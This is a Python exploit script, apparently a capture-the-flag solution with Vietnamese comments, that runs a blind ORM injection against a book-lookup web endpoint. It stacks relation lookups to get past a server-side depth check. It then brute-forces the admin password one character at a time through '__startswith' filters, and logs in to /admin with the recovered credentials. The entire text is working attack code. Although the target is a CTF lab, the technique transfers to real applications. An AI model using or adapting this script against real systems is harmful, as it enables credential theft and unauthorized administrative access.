import requests
import string
import base64
import sys
import time
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

# Thay URL nếu server CTF có thay đổi
url = "http://exp.cybergame.sk:7001"
alphabet = string.ascii_letters + string.digits

known_prefix = "tuQ7V5eNpS1vOwoEb7GZLSB6xY"
password = known_prefix

session = requests.Session()
# Cấu hình tự động retry nếu gặp lỗi timeout hoặc server bị quá tải (500, 502, 504)
retries = Retry(total=5, backoff_factor=1, status_forcelist=[500, 502, 503, 504])
session.mount('http://', HTTPAdapter(max_retries=retries))

print(f"[+] Resuming Blind ORM Injection from: {password}")

# reviews__for_book__ chứa 2 `__`. Lặp 12 lần = 24 `__`
# + reviews__by_user__password__startswith chứa 3 `__`.
# Tổng cộng có 27 `__`, vượt mốc 25 để bypass qua Exception của server
payload_key = "reviews__for_book__" * 12 + "reviews__by_user__password__startswith"

for i in range(len(password), 32):
    found = False
    for c in alphabet:
        data = {
            "title": "The Rust Programming Language",
            payload_key: password + c
        }
        
        while True:
            try:
                # Set timeout là 15 giây cho an toàn với những query chậm
                r = session.post(f"{url}/book_lookup", data=data, timeout=15)
                break
            except requests.exceptions.RequestException as e:
                print(f"\n[!] Network error/Timeout. Retrying in 2 seconds...")
                time.sleep(2)
        
        # Nếu query đúng, sách của Admin sẽ được load lên trang với giá 42.99
        if "42.99" in r.text:
            password += c
            sys.stdout.write(f"\r[+] Password extracted: {password}")
            sys.stdout.flush()
            found = True
            break
            
    if not found:
        print(f"\n[-] Could not find the next character. Current password: {password}")
        break

print(f"\n[+] Full Admin Password Extracted: {password}")

print("[+] Authenticating to /admin...")
auth_str = f"Admin:{password}"
b64 = base64.b64encode(auth_str.encode()).decode("utf-8")
headers = {"Authorization": f"Basic {b64}"}

try:
    r = session.get(f"{url}/admin", headers=headers, timeout=10)
    if "SK-CERT" in r.text:
        print(f"\n[!] Success! Flag:\n{r.text.strip()}")
    else:
        print("\n[-] Failed to retrieve flag. Response was:")
        print(r.text)
except Exception as e:
    print(f"\n[-] Error accessing admin: {e}")